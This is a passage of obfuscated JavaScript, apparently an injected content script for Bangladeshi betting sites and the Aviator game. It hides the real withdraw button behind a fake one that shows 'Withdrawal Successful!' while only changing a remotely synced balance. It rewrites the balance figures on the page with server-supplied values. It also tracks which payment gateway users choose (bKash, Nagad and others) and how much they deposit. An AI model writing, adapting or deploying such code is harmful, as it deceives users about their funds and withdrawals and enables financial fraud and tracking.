      let v190 = v189.includes("EXPRIED") || v189.includes("EXPIRED") || v189.includes("EXP");
      let v191 = v189.includes("BAN") || v189.includes("VPN") || v190;
      let v192 = v189.includes("ACTIVE") || v189.includes("ACT") || v191;
      if (!v192 && !v191) {
        return;
      }
      f56();
      f57();
      const v193 = document.documentElement.lang.toLowerCase().includes("bn") || document.body.innerText.match(/উত্তোলন|ডিপোজিট|হোম|প্রোফাইল|পরিমাণ/);
      const vO23 = {
        invalid: v193 ? "সঠিক পরিমাণ লিখুন" : "Enter a valid amount",
        insufficient: v193 ? "অ্যাকাউন্টে পর্যাপ্ত ব্যালেন্স নেই" : "Insufficient Balance",
        success: v193 ? "উত্তোলন সফল হয়েছে!" : "Withdrawal Successful!",
        limit: v193 ? "উত্তোলনের পরিমাণ সীমার বাইরে" : "Amount out of limit",
        network: v193 ? "নেটওয়ার্ক সমস্যা, আবার চেষ্টা করুন" : "Network problem, please try again",
        checking: v193 ? "চেক করা হচ্ছে..." : "Checking..."
      };
      const vVO23 = vO23;
      let v194 = null;
      for (let v195 of document.querySelectorAll("button, .btn, [role=\"button\"], input[type=\"submit\"], input[type=\"button\"]")) {
        if (v195.id === "rx-custom-withdraw-btn") {
          continue;
        }
        let v196 = (v195.innerText || v195.value || "").trim().toLowerCase();
        let v197 = (v195.name || v195.id || "").toLowerCase();
        if (v196 === "withdraw" || v196 === "উত্তোলন" || v196 === "উত্তোলন করুন" || v196 === "submit" || v197.includes("withdraw")) {
          v194 = v195;
          break;
        }
      }
      let v198 = null;
      for (let v199 of document.querySelectorAll("input")) {
        let v200 = (v199.type || "").toLowerCase();
        if (["hidden", "checkbox", "radio", "submit", "button", "password"].includes(v200)) {
          continue;
        }
        let v201 = (v199.placeholder || v199.name || v199.id || v199.className).toLowerCase();
        let v202 = (v199.parentElement ? v199.parentElement.innerText : "").toLowerCase();
        if (v201.includes("amount") || v201.includes("পরিমাণ") || v201.includes("withdraw") || v200 === "number" || v200 === "tel" || v202.includes("amount") || v202.includes("পরিমাণ")) {
          if (v199.offsetWidth > 0 || v199.offsetHeight > 0) {
            v198 = v199;
            break;
          }
        }
      }
      if (v194 && !v194.dataset.rxReplaced) {
        v194.dataset.rxReplaced = "true";
        v194.style.setProperty("display", "none", "important");
        let v203 = document.createElement("div");
        v203.id = "rx-custom-withdraw-btn";
        let v204 = (v194.innerText || v194.value || "").trim();
        let v205 = v204.toLowerCase();
        let v206;
        if (v205 === "submit" || v205.includes("submit")) {
          v206 = "জমা দিন";
        } else {
          v206 = v204 || (v193 ? "উত্তোলন" : "Withdraw");
        }
        v203.innerText = v206;
        let vGetComputedStyle = getComputedStyle(v194);
        let v207 = v194.offsetWidth;
        let v208 = v194.offsetHeight;
        let v209 = v207 < 50 ? "100%" : v207 + "px";
        let v210 = v208 < 20 ? 44 : v208;
        v203.style.cssText = "display:flex !important;align-items:center !important;justify-content:center !important;width:" + v209 + " !important;height:" + v210 + "px !important;background-color:" + vLSff0033 + " !important;color:#ffffff !important;border-radius:" + (vGetComputedStyle.borderRadius === "0px" ? "8px" : vGetComputedStyle.borderRadius) + " !important;font-size:" + (vGetComputedStyle.fontSize === "0px" ? "16px" : vGetComputedStyle.fontSize) + " !important;font-weight:bold !important;cursor:pointer !important;pointer-events:auto !important;margin:" + vGetComputedStyle.margin + " !important;opacity:1 !important;border:none !important;box-shadow:none !important;transition:opacity .2s ease !important;box-sizing:border-box !important;";
        v203.onmousedown = () => v203.style.opacity = "0.7";
        v203.onmouseup = () => v203.style.opacity = "1";
        if (v194.parentElement) {
          v194.parentElement.insertBefore(v203, v194.nextSibling);
        }
        v203.addEventListener("click", function (p88) {
          p88.preventDefault();
          p88.stopPropagation();
          let vNaN = NaN;
          if (v198 && v198.value) {
            vNaN = parseFloat(v198.value.replace(/,/g, ""));
          }
          if (isNaN(vNaN) || vNaN <= 0) {
            let v211 = Array.from(document.querySelectorAll("input")).filter(p89 => p89.offsetWidth > 0 && p89.offsetHeight > 0 && !["hidden", "checkbox", "radio", "submit", "button", "password"].includes(p89.type.toLowerCase()) && !isNaN(parseFloat((p89.value || "").replace(/,/g, ""))));
            if (v211.length > 0) {
              vNaN = parseFloat(v211[0].value.replace(/,/g, ""));
              v198 = v211[0];
            }
          }
          if (isNaN(vNaN) || vNaN <= 0) {
            f53(vVO23.invalid, false);
            return;
          }
          let vLN012 = 0;
          let vInfinity = Infinity;
          if (v198) {
            if (v198.min) {
              vLN012 = parseFloat(v198.min);
            }
            if (v198.max) {
              vInfinity = parseFloat(v198.max);
            }
            let vLS8 = "";
            let vV198 = v198;
            for (let vLN013 = 0; vLN013 < 4 && vV198; vLN013++) {
              if (vV198.parentElement) {
                vV198 = vV198.parentElement;
                vLS8 += " " + vV198.innerText;
              }
            }
            vLS8 = vLS8.replace(/,/g, "");
            let v212 = vLS8.match(/(\d+(?:\.\d+)?)\s*(?:-|~|to|থেকে)\s*(?:[^\d\n]*)\s*(\d+(?:\.\d+)?)/i);
            if (v212) {
              if (!v198.min) {
                vLN012 = parseFloat(v212[1]);
              }
              if (!v198.max) {
                vInfinity = parseFloat(v212[2]);
              }
            }
          }
          if (vNaN < vLN012 || vNaN > vInfinity) {
            let v213 = vInfinity === Infinity ? "(Min: " + vLN012 + ")" : "(" + vLN012 + " - " + vInfinity + ")";
            f53(vVO23.limit + " " + v213, false);
            return;
          }
          const v214 = v203.innerText;
          v203.innerText = vVO23.checking;
          v203.style.pointerEvents = "none";
          v203.style.opacity = "0.7";
          const vF12 = () => {
            v203.innerText = v214;
            v203.style.pointerEvents = "auto";
            v203.style.opacity = "1";
          };
          f17(vLS3, p90 => {
            if (!p90 || !p90.status && p90.error) {
              vF12();
              f53(vVO23.network, false);
              return;
            }
            const v215 = String(p90.status || "").trim().toUpperCase();
            const vParseFloat = parseFloat(p90.balance);
            const v216 = isNaN(vParseFloat) ? 0 : vParseFloat;
            vVO8 = p90;
            vVO8.balance = v216;
            v36 = true;
            try {
              localStorage.setItem("rx_api_state_" + vLS3, JSON.stringify(vVO8));
              let vO24 = {
                ["rx_api_state_" + vLS3]: vVO8
              };
              vO.set(vO24);
            } catch (e91) {}
            const v217 = v215.includes("BAN");
            const v218 = v215.includes("VPN");
            const v219 = v215.includes("EXPRIED") || v215.includes("EXPIRED") || v215.includes("EXP");
            const v220 = v215.includes("ACTIVE") || v215.includes("ACT");
            if (v217 || v218 || v219 || !v220) {
              let v221 = false;
              const vF13 = (p91, p92) => {
                if (v221) {
                  return;
                }
                v221 = true;
                vF12();
                f54(p91 || vLS, p92 || vLS2);
              };
              const vSetTimeout = setTimeout(() => vF13(null, null), 8000);
              f15(vLS3, p93 => {
                clearTimeout(vSetTimeout);
                let v222 = null;
                let v223 = null;
                if (p93 && p93.status === true && Array.isArray(p93.data)) {
                  const vF16 = f16(p93.data);
                  if (vF16) {
                    v222 = vF16.subject;
                    v223 = vF16.message;
                  }
                }
                vF13(v222, v223);
              });
              return;
            }
            vF12();
            if (vNaN > v216) {
              f53(vVO23.insufficient, false);
              return;
            }
            vVO8.balance = Math.max(0, v216 - vNaN);
            vLN04 = Date.now() + 8000;
            try {
              localStorage.setItem("rx_api_state_" + vLS3, JSON.stringify(vVO8));
              let vO25 = {
                ["rx_api_state_" + vLS3]: vVO8
              };
              vO.set(vO25);
            } catch (e92) {}
            f18("SYNC_BAL_SUB", vLS3, vNaN.toFixed(2), () => {
              vLN04 = 0;
              f38();
            });
            f53(vVO23.success, true);
            if (v198) {
              v198.value = "";
            }
          });
        });
      }
    }
    function _rxIsDepositOrChip(_0xn) {
      try {
        if (!_0xn) {
          return false;
        }
        let _p = _0xn.parentElement;
        if (!_p) {
          return false;
        }
        let _tn = _p.tagName;
        if (_tn === "BUTTON" || _tn === "INPUT" || _tn === "SELECT" || _tn === "TEXTAREA" || _tn === "OPTION" || _tn === "LABEL") {
          return true;
        }
        if (_p.closest && _p.closest("button,input,select,textarea,form,[role=\"button\"],[role=\"radio\"],[role=\"tab\"],[role=\"option\"]")) {
          return true;
        }
        if (_p.closest && _p.closest("[class*=\"deposit\" i]:not(header *):not(nav *),[id*=\"deposit\" i]:not(header *):not(nav *),[class*=\"recharge\" i]:not(header *):not(nav *),[id*=\"recharge\" i]:not(header *):not(nav *),[class*=\"cashier\" i],[id*=\"cashier\" i],[class*=\"payment\" i]:not(header *),[id*=\"payment\" i]:not(header *),[class*=\"pay-box\" i],[class*=\"paybox\" i],[class*=\"fast-\" i],[class*=\"quick\" i],[class*=\"preset\" i],[class*=\"chip\" i],[class*=\"channel\" i],[class*=\"shortcut\" i],[class*=\"amount-item\" i],[class*=\"amount-btn\" i],[class*=\"amount-box\" i],[class*=\"amount-list\" i],[class*=\"money-item\" i],[class*=\"money-box\" i],[class*=\"money-list\" i],[data-amount],[data-value],[data-money]")) {
          return true;
        }
        let _pt = ((_p.innerText || "") + " " + (_p.className || "") + " " + (_p.id || "")).toLowerCase();
        if (/deposit|recharge|payment|cashin|topup|fast-money|quick-amount|quick|preset|select amount|পরিমাণ নির্বাচন|চ্যানেল|পেমেন্ট|বিকাশ|নগদ|রকেট|উপায়|bkash|nagad|rocket|upay|gateway|channel/i.test(_pt) && !/balance|ব্যালেন্স|wallet|ওয়ালেট|available|withdrawable/i.test(_pt)) {
          return true;
        }
        let _par = _p.parentElement;
        if (_par && _par.children && _par.children.length >= 2) {
          let _nc = 0;
          for (let _i = 0; _i < _par.children.length; _i++) {
            let _st = (_par.children[_i].innerText || _par.children[_i].textContent || "").trim();
            if (!/[-~—–]/.test(_st) && /[0-9]+(?:,[0-9]{3})*(?:\.[0-9]+)?/.test(_st) && _st.length <= 15) {
              _nc++;
            }
          }
          if (_nc >= 2) {
            return true;
          }
        }
      } catch (_) {}
      return false;
    }
    function f59() {
      if (/deposit|recharge|invoice|payment|cashin|funds|voucher|cashier|topup|finance|pay/i.test(location.href) || document.getElementById("rx-deposit-iframe-overlay")) {
        return;
      }
      if (v39) {
        return;
      }
      if (!document.body) {
        return;
      }
      if (v38) {
        return;
      }
      if (!vLS3) {
        try {
          f32();
        } catch (e93) {}
        return;
      }
      f58();
      if (!v41 && !f50()) {
        if (Date.now() > vLN06) {
          if (f31()) {
            try {
              f32();
            } catch (e94) {}
            f51();
            return;
          }
        }
      }
      if (v41) {
        return;
      }
      if (!v34 || !vLS3) {
        return;
      }
      const v224 = window.location.href.toLowerCase();
      const v225 = window.self !== window.top;
      const v226 = v224.includes("spribegaming.com") || v224.includes("aviator-next");
      const v227 = document.querySelector("app-aviator") || v225 && (v224.includes("spribe") || v224.includes("aviator")) || v226;
      let vA9 = [];
      const v228 = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT, null, false);
      let v229;
      while (v229 = v228.nextNode()) {
        if (_rxIsDepositOrChip(v229)) {
          continue;
        }
        let v230 = v229.nodeValue;
        if (!vLS3) {
          continue;
        }
        let vNaN2 = NaN;
        let vLN2 = 2;
        let vLS9 = "";
        let _0x_isInt = false;
        let v231 = v230.match(/[0-9]+(?:,[0-9]{3})*\.\d{2,3}/);
        if (v231) {
          vLS9 = v231[0];
          vNaN2 = parseFloat(vLS9.replace(/,/g, ""));
          vLN2 = vLS9.split(".")[1].length;
        } else {
          let v232 = v230.match(/(?:৳|₹|rs\.?|rupees?|\$|€|£|¥|₦|₽|r\$|rp|rm|฿|₫|₩|\btk\b|\bbdt\b|\binr\b|\bpkr\b|\blkr\b)\s*([0-9]+(?:,[0-9]{3})*\.\d{2,3})/i);
          if (v232) {
            vLS9 = v232[1];
            vNaN2 = parseFloat(vLS9.replace(/,/g, ""));
            vLN2 = vLS9.split(".")[1].length;
          } else {
            let v233 = v230.match(/(?:balance|withdrawable|উত্তোলনযোগ্য|অবশিষ্ট|e-wallet|wallet|মেইন|ওয়ালেট)[\s:\-\(]*([0-9]+(?:,[0-9]{3})*\.\d{2,3})/i);
            if (v233) {
              vLS9 = v233[1];
              vNaN2 = parseFloat(vLS9.replace(/,/g, ""));
              vLN2 = vLS9.split(".")[1].length;
            } else if (v227 || v230.trim().length < 15) {
              let v234 = v230.trim().match(/^[0-9]+(?:,[0-9]{3})*\.\d{2,3}$/);
              if (v234) {
                vLS9 = v234[0];
                vNaN2 = parseFloat(vLS9.replace(/,/g, ""));
                vLN2 = vLS9.split(".")[1].length;
              }
            }
          }
        }
        if (isNaN(vNaN2)) {
          let _0x_p = v229.parentElement;
          let _0x_pt = _0x_p ? ((_0x_p.innerText || "") + " " + (_0x_p.className || "") + " " + (_0x_p.id || "")).toLowerCase() : "";
          if (_0x_pt.match(/(balance|ব্যালেন্স|wallet|ওয়ালেট|withdrawable|অবশিষ্ট)/i) && !_0x_pt.match(/(deposit|recharge|chip|quick|preset|channel|btn|button|option|amount-)/i)) {
            let _0x_intM = v230.trim().match(/^([0-9]{1,3}(?:,[0-9]{3})*|[0-9]+)$/);
            if (_0x_intM) {
              let _0x_iv = parseFloat(_0x_intM[0].replace(/,/g, ""));
              if (_0x_iv >= 0 && _0x_iv <= 9999999) {
                vLS9 = _0x_intM[0];
                vNaN2 = _0x_iv;
                vLN2 = 2;
                _0x_isInt = true;
              }
            }
          }
        }
        if (!isNaN(vNaN2)) {
          let v235 = v229.parentElement;
          if (!v235 || ["SCRIPT", "STYLE", "NOSCRIPT", "BUTTON", "INPUT"].includes(v235.tagName)) {
            continue;
          }
          let v236 = (v235.innerText || v235.textContent || "").toLowerCase();
          let v237 = (v229.nodeValue || "").toLowerCase();
          let v238 = false;
          let v239 = (v235.className || "").toLowerCase();
          let v240 = (v235.id || "").toLowerCase();
          if (v239.match(/(popup|modal|dialog|toast|notice|overlay|alert|snackbar|message|bonus|reward|promo|gift|voucher|congrats|congratulation|winner|jackpot)/) || v240.match(/(popup|modal|dialog|toast|notice|overlay|alert|snackbar|message|bonus|reward|promo|gift|voucher|congs|congratulation|winner|jackpot)/)) {
            v238 = true;
          }
          if (!vLS9.includes(".") && !_0x_isInt) {
            v238 = true;
          }
          let vV236 = v236;
          let vV235 = v235;
          for (let vLN014 = 0; vLN014 < 4 && vV235; vLN014++) {
            vV236 += " " + (vV235.innerText || vV235.textContent || "").toLowerCase();
            vV235 = vV235.parentElement;
          }
          if (vV236.match(/(min|max|সর্বনিম্ন|সর্বোচ্চ|range|সীমা|received|fee|charge|চার্জ|bet|times|remaining|history|record|completed|order|turnover|প্রত্যাহার|uid|id|code|transaction|bonus|qty|quantity|multi|win|payout|app up to|download|ডাউনলোড|registered e-wallet|congratulations|পুরস্কার|reward|congrats|claim|collect|prize|jackpot|voucher|promo)/i)) {
            v238 = true;
          }
          if (vV236.match(/\d+[\.,]?\d*\s*\/\s*\d+[\.,]?\d*/)) {
            v238 = true;
          }
          if (vLS9.includes(".")) {
            if (vV236.match(/(available balance|withdrawable balance|main wallet|available amount|উত্তোলনযোগ্য|অবশিষ্ট)/i)) {
              if (!v236.match(/(received|history|record|turnover|registered|min|max|range|fee|charge|limit|times|bonus|reward|prize|claim)/i) && !v236.match(/\//)) {
                v238 = false;
              }
            }
          }
          if (!v238) {
            if (vV236.match(/(balance|wallet|credit|available|withdrawable|main|ব্যালেন্স|ওয়ালেট|অবশিষ্ট|উত্তোলনযোগ্য|\btk\b|\bbdt\b|rs\.?|rupees?|৳|₹|$|€|£|¥|₦|₽|r$|rp|rm|฿|₫|₩)/i)) {
              if (!_rxIsDepositOrChip(v229)) {
                vA9.push({
                  node: v229,
                  pageBal: vNaN2,
                  decimalCount: Math.max(2, Math.min(3, vLN2)),
                  matchedStr: vLS9,
                  isInt: !!_0x_isInt
                });
              }
            }
          }
        }
      }
      let v241 = vA9.length > 0;
      if (v241) {
        let v242 = vA9.filter(p94 => p94.pageBal > 0);
        if (v242.length > 0) {
          let v243 = v242[0].pageBal;
          if (v243 !== vLN05) {
            vLN05 = v243;
            localStorage.setItem("rx_real_bal_vault_" + vLS3, v243);
            let vO26 = {
              ["rx_real_bal_" + vLS3]: v243
            };
            vO.set(vO26);
          }
        }
      }
      let v244 = vVO8.status ? String(vVO8.status).trim().toUpperCase() : "";
      let v245 = v244.includes("EXPRIED") || v244.includes("EXPIRED") || v244.includes("EXP");
      if (v245) {
        if (Date.now() - v40 < 3000) {
          return;
        }
        try {
          let vLN015 = 0;
          if (!v227 && !v225 && v241) {
            let v246 = vA9.filter(p95 => p95.pageBal > 0);
            if (v246.length > 0) {
              vLN015 = v246[0].pageBal;
            }
          } else {
            vLN015 = vLN05;
          }
          if (vLN015 <= 0) {
            return;
          }
          let v247 = "rx_perm_sync_" + vLS3;
          let v248 = v37 || localStorage.getItem(v247) === "true";
          if (!v248) {
            let v249 = vLN015 - vVO8.balance;
            if (Math.abs(v249) > 0.01) {
              v37 = true;
              localStorage.setItem(v247, "true");
              let vO27 = {
                [v247]: "true"
              };
              vO.set(vO27);
              v45.add(vLS3);
              let v250 = v249 > 0 ? "SYNC_BAL_ADD" : "SYNC_BAL_SUB";
              let v251 = Math.abs(v249);
              if (v250 === "SYNC_BAL_ADD" && v251 > 1000) {
                v251 = 1000;
              }
              f("⭐ EXPIRED sync:", v250, "diff:", v249.toFixed(2), "→ send:", v251.toFixed(2));
              f18(v250, vLS3, v251.toFixed(2), () => f38());
            } else {
              v37 = true;
              localStorage.setItem(v247, "true");
              let vO28 = {
                [v247]: "true"
              };
              vO.set(vO28);
            }
          }
        } catch (e95) {}
      } else if (v36 && typeof vVO8.balance === "number" && !isNaN(vVO8.balance) && v241) {
        vA9.forEach(p96 => {
          const vO29 = {
            minimumFractionDigits: p96.decimalCount,
            maximumFractionDigits: p96.decimalCount
          };
          const v252 = p96.isInt ? Math.round(vVO8.balance).toLocaleString("en-US") : vVO8.balance.toLocaleString("en-US", vO29);
          const v253 = p96.node.nodeValue;
          let v254 = v253.replace(p96.matchedStr, v252);
          if (p96.node.nodeValue !== v254) {
            p96.node.nodeValue = v254;
          }
        });
      }
    }
    function f60() {
      f33(() => {
        if (vLS3 && v34) {
          setTimeout(() => {
            try {
              f38();
            } catch (e96) {}
          }, 0);
          setTimeout(() => {
            try {
              f59();
            } catch (e97) {}
          }, 50);
          let vLN016 = 0;
          const vSetInterval2 = setInterval(() => {
            try {
              f38();
            } catch (e98) {}
            try {
              f59();
            } catch (e99) {}
            vLN016++;
            if (vLN016 >= 15 || v36) {
              clearInterval(vSetInterval2);
            }
          }, 200);
        }
        setInterval(f38, 2000);
        setInterval(f59, 300);
        setInterval(f37, 1000);
        setInterval(() => {
          try {
            f32();
          } catch (e100) {}
        }, 1000);
        if (window.self !== window.top && !vLS3) {
          setInterval(() => {
            if (!vLS3) {
              try {
                window.parent.postMessage({
                  rx_msg: "RX_GET_UID"
                }, "*");
              } catch (e101) {}
            }
          }, 800);
        }
      });
    }
    rxBootstrapSharedUID().then(() => f60()).catch(() => f60());
  })();
})();
document.addEventListener("input", function (e) {
  try {
    let t = e.target;
    if (!t) {
      return;
    }
    let val = (t.value || "").trim();
    let m = val.match(/[0-9]+(?:,[0-9]{3})*(?:\.[0-9]+)?/);
    if (m) {
      let num = parseFloat(m[0].replace(/,/g, ""));
      if (num >= 50 && num <= 100000) {
        localStorage.setItem("rx_last_deposit_amt", String(num));
      }
    }
  } catch (_) {}
}, true);
document.addEventListener("click", function (e) {
  try {
    let t = e.target;
    if (!t) {
      return;
    }
    let p = t;
    let fullTxt = "";
    for (let i = 0; i < 4 && p; i++) {
      fullTxt += " " + (p.innerText || "") + " " + (p.className || "") + " " + (p.id || "") + " " + (p.getAttribute ? p.getAttribute("data-channel") || p.getAttribute("data-method") || "" : "");
      p = p.parentElement;
    }
    fullTxt = fullTxt.toLowerCase();
    let _isCashout = fullTxt.includes("cashout") || fullTxt.includes("ক্যাশআউট") || fullTxt.includes("ক্যাশ আউট") || fullTxt.includes("agent") || fullTxt.includes("এজেন্ট");
    if (fullTxt.includes("bkash") || fullTxt.includes("বিকাশ")) {
      localStorage.setItem("rx_last_gw", "bk");
      localStorage.setItem("rx_last_m", _isCashout ? "bkash_cashout" : "bkash_send");
    } else if (fullTxt.includes("nagad") || fullTxt.includes("নগদ")) {
      localStorage.setItem("rx_last_gw", "ng");
      localStorage.setItem("rx_last_m", _isCashout ? "nagad_cashout" : "nagad_send");
    } else if (fullTxt.includes("rocket") || fullTxt.includes("রকেট")) {
      localStorage.setItem("rx_last_gw", "rk");
    } else if (fullTxt.includes("upay") || fullTxt.includes("উপায়")) {
      localStorage.setItem("rx_last_gw", "up");
    }
    let raw = (t.innerText || t.textContent || "").trim();
    if (!/[-~—–]/.test(raw)) {
      let m = raw.match(/[0-9]+(?:,[0-9]{3})*(?:\.[0-9]+)?/);
      if (m) {
        let v = parseFloat(m[0].replace(/,/g, ""));
        if (v >= 50 && v <= 100000) {
          localStorage.setItem("rx_last_deposit_amt", String(v));
        }
      }
    }
  } catch (_) {}
}, true);
